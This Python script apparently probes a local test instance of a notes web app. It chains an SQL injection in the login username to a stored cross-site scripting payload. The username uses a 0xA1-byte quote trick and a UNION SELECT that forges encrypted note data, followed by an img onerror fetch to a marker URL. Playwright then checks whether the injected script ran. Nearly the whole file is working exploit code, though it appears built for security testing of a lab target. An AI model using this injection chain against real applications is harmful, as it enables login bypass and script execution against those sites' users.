#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
from pathlib import Path
from urllib.parse import urlencode

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from playwright.sync_api import sync_playwright


def b64(raw: bytes) -> str:
    return base64.b64encode(raw).decode("ascii")


def derive_key(username: str, password: str) -> bytes:
    salt = ("varnished-notes:v1:" + username).encode()
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 200000, 32)


def seal_for_note(key: bytes, plaintext: str) -> tuple[str, str]:
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(nonce, plaintext.encode(), None)
    return b64(nonce), b64(ct)


def make_injection(payload_tail: str, password: str) -> tuple[str, str]:
    key = derive_key("ignored", password)
    nonce_b64, ct_b64 = seal_for_note(key, "stage1 union note body")
    raw = (
        b"\xa1' UNION SELECT 0x"
        + nonce_b64.encode().hex().encode()
        + b",0x"
        + ct_b64.encode().hex().encode()
        + b" -- "
        + payload_tail.encode()
    )
    return b64(raw), key.hex()


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://127.0.0.1:443")
    ap.add_argument("--out", default="/tmp/sqli_session_username_dom_probe.json")
    args = ap.parse_args()
    base = args.base.rstrip("/")
    payload = "<img src=x onerror=\"fetch('/__xss_sqli_session_username__')\">"
    username_b64, key_hex = make_injection(payload, "pw_sqli_session")

    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=os.environ.get("CHROMIUM_PATH") or "/usr/bin/chromium", args=["--no-sandbox"])
        context = browser.new_context(ignore_https_errors=True)
        requests: list[str] = []
        context.on("request", lambda req: requests.append(req.url))
        page = context.new_page()
        page.goto(base + "/login", wait_until="domcontentloaded")
        page.evaluate(
            """async ([username, key]) => {
              await fetch('/login', {
                method: 'POST',
                credentials: 'include',
                headers: {'Content-Type': 'application/x-www-form-urlencoded'},
                body: new URLSearchParams({username, key})
              });
            }""",
            [username_b64, key_hex],
        )
        page.goto(base + "/note", wait_until="domcontentloaded")
        page.wait_for_timeout(750)
        result = {
            "h1_text": page.locator("h1").inner_text(),
            "h1_html": page.locator("h1").inner_html(),
            "note_view_html": page.locator("#note-view").inner_html(),
            "marker_requests": [u for u in requests if "__xss_sqli_session_username__" in u],
            "page_compact": " ".join(page.content().split())[:3000],
        }
        browser.close()

    Path(args.out).write_text(json.dumps(result, indent=2))
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
